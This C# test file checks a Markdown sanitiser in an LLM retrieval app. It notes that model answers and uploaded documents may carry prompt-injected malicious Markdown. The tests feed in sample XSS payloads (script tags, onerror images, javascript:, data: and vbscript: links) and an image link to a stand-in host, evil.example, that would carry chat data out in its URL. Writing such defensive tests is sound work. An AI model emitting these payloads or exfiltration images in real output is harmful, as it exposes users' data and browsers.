using LlmRag.Web.Components.Shared;

namespace LlmRag.Tests.Web;

/// <summary>模型的回答與文件內容都可能含有惡意 Markdown（例如藏在上傳文件裡的提示注入），渲染前必須先中和。</summary>
public class SafeMarkdownTests
{
    [Fact]
    public void ToHtml_RendersBasicMarkdown()
    {
        var html = SafeMarkdown.ToHtml("# 標題\n\n**粗體** 與 `code`\n\n- 一\n- 二");

        Assert.Contains("<h1", html);
        Assert.Contains("<strong>粗體</strong>", html);
        Assert.Contains("<code>code</code>", html);
        Assert.Contains("<li>二</li>", html);
    }

    [Fact]
    public void ToHtml_RendersTablesAndCodeBlocks()
    {
        var html = SafeMarkdown.ToHtml("| a | b |\n|---|---|\n| 1 | 2 |\n\n```csharp\nvar x = 1;\n```");

        Assert.Contains("<table", html);
        Assert.Contains("<pre><code", html);
    }

    [Fact]
    public void ToHtml_EscapesRawHtml()
    {
        var html = SafeMarkdown.ToHtml("<script>alert(1)</script> <img src=x onerror=alert(1)>");

        Assert.DoesNotContain("<script", html);
        Assert.DoesNotContain("<img", html);
    }

    [Theory]
    [InlineData("[點我](javascript:alert(1))")]
    [InlineData("[點我](JaVaScRiPt:alert(1))")]
    [InlineData("[點我](data:text/html;base64,PHNjcmlwdD4=)")]
    [InlineData("[點我](vbscript:msgbox(1))")]
    public void ToHtml_NeutralizesDangerousLinkSchemes(string markdown)
    {
        var html = SafeMarkdown.ToHtml(markdown);

        Assert.DoesNotContain("javascript:", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("data:", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("vbscript:", html, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("點我", html);
    }

    [Theory]
    [InlineData("[文件](https://example.com/a)", "https://example.com/a")]
    [InlineData("[信箱](mailto:a@example.com)", "mailto:a@example.com")]
    [InlineData("[相對](/docs/a)", "/docs/a")]
    public void ToHtml_KeepsSafeLinks(string markdown, string expectedHref)
    {
        Assert.Contains($"href=\"{expectedHref}\"", SafeMarkdown.ToHtml(markdown));
    }

    [Fact]
    public void ToHtml_DoesNotLoadExternalImages()
    {
        // 圖片網址可被用來把對話內容偷偷帶出去（把資料編進網址），所以不渲染成 <img>
        var html = SafeMarkdown.ToHtml("![secret](http://evil.example/?q=機密)");

        Assert.DoesNotContain("<img", html);
        Assert.Contains("secret", html);
    }

    [Fact]
    public void ToHtml_NullOrEmpty_ReturnsEmpty()
    {
        Assert.Equal("", SafeMarkdown.ToHtml(null));
        Assert.Equal("", SafeMarkdown.ToHtml(""));
    }
}

public class SafeMarkdownAutolinkTests
{
    [Theory]
    [InlineData("<javascript:alert(1)>")]
    [InlineData("<data:text/html,hi>")]
    [InlineData("[ref][1]\n\n[1]: javascript:alert(1)")]
    public void ToHtml_NeutralizesAutolinksAndReferenceLinks(string markdown)
    {
        var html = SafeMarkdown.ToHtml(markdown);

        Assert.DoesNotContain("javascript:", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("data:", html, StringComparison.OrdinalIgnoreCase);
    }
}
